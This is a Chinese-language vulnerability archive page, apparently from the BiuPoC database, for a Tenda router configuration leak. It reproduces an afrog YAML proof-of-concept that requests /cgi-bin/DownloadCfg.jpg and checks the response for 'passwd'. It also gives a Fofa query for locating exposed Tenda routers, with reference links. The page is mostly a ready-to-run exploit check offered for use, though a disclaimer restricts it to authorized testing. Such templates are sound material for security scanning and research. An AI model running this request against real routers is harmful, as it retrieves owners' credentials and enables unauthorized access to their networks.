---
title: 'tenda-downloadcfg-leak: Tenda 敏感信息泄露'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Tenda
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tenda-downloadcfg-leak.yaml
biupoc_url: https://poc.biu.life/ti/bhlY0woWucKgaz36mEAzgJAAbBCdGnGwyz1jk4P-88WhslFfyNka6NLCRoi2-lvf5z4urfBms49CaWvZkDBEKz0hXFGNtR0
references:
- https://github.com/emadshanab/nuclei-templates852/blob/main/Tenda%20%E8%B7%AF%E7%94%B1%E5%99%A8%20DownloadCfg%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.yaml
- https://blog.csdn.net/weixin_29327525/article/details/159184255
- https://github.com/yujiangxian/pocwiki/blob/main/Tenda/Tenda%E8%B7%AF%E7%94%B1%E5%99%A8DownloadCfg%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/bonelee/p/16940739.html
- https://www.gm7.org/archives/42470
- https://github.com/adysec/POC/blob/main/wpoc/Tenda/Tenda%E8%B7%AF%E7%94%B1%E5%99%A8%E8%B4%A6%E5%8F%B7%E5%AF%86%E7%A0%81%E6%B3%84%E9%9C%B2.md
- https://blog.csdn.net/m0_46381222/article/details/143284041
- https://blog.csdn.net/weixin_68647219/article/details/132021616
- https://blog.csdn.net/weixin_29327525/article/details/159032593
- https://github.com/Madgeaaaaa/MY_VULN_2/blob/main/Tenda/VULN11.md
- https://boschko.ca/tenda_ac1200_router/
- https://www.cvedetails.com/cve/CVE-2025-14286/
- https://www.sentinelone.com/vulnerability-database/cve-2026-30140/
---

# tenda-downloadcfg-leak: Tenda 敏感信息泄露

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bhlY0woWucKgaz36mEAzgJAAbBCdGnGwyz1jk4P-88WhslFfyNka6NLCRoi2-lvf5z4urfBms49CaWvZkDBEKz0hXFGNtR0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Tenda
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fofa: app="Tenda-路由器"

## PoC

```yaml
id: tenda-downloadcfg-leak

info:
  name: Tenda 敏感信息泄露
  author: zan8in
  severity: high
  verified: true
  description: |-
    Fofa: app="Tenda-路由器"
  tags: tenda,route,leak
  created: 2024/01/07

rules:
  r0:
    request:
      method: GET
      path: /cgi-bin/DownloadCfg.jpg
    expression: response.status == 200 && response.body.bcontains(b'passwd')
expression: r0()
```

独立文件：[`pocs/2025/2025_tenda-downloadcfg-leak-tenda-敏感信息泄露.yaml`](../../pocs/2025/2025_tenda-downloadcfg-leak-tenda-敏感信息泄露.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tenda-downloadcfg-leak.yaml
- https://github.com/emadshanab/nuclei-templates852/blob/main/Tenda%20%E8%B7%AF%E7%94%B1%E5%99%A8%20DownloadCfg%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.yaml
- https://blog.csdn.net/weixin_29327525/article/details/159184255
- https://github.com/yujiangxian/pocwiki/blob/main/Tenda/Tenda%E8%B7%AF%E7%94%B1%E5%99%A8DownloadCfg%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/bonelee/p/16940739.html
- https://www.gm7.org/archives/42470
- https://github.com/adysec/POC/blob/main/wpoc/Tenda/Tenda%E8%B7%AF%E7%94%B1%E5%99%A8%E8%B4%A6%E5%8F%B7%E5%AF%86%E7%A0%81%E6%B3%84%E9%9C%B2.md
- https://blog.csdn.net/m0_46381222/article/details/143284041
- https://blog.csdn.net/weixin_68647219/article/details/132021616
- https://blog.csdn.net/weixin_29327525/article/details/159032593
- https://github.com/Madgeaaaaa/MY_VULN_2/blob/main/Tenda/VULN11.md
- https://boschko.ca/tenda_ac1200_router/
- https://www.cvedetails.com/cve/CVE-2025-14286/
- https://www.sentinelone.com/vulnerability-database/cve-2026-30140/
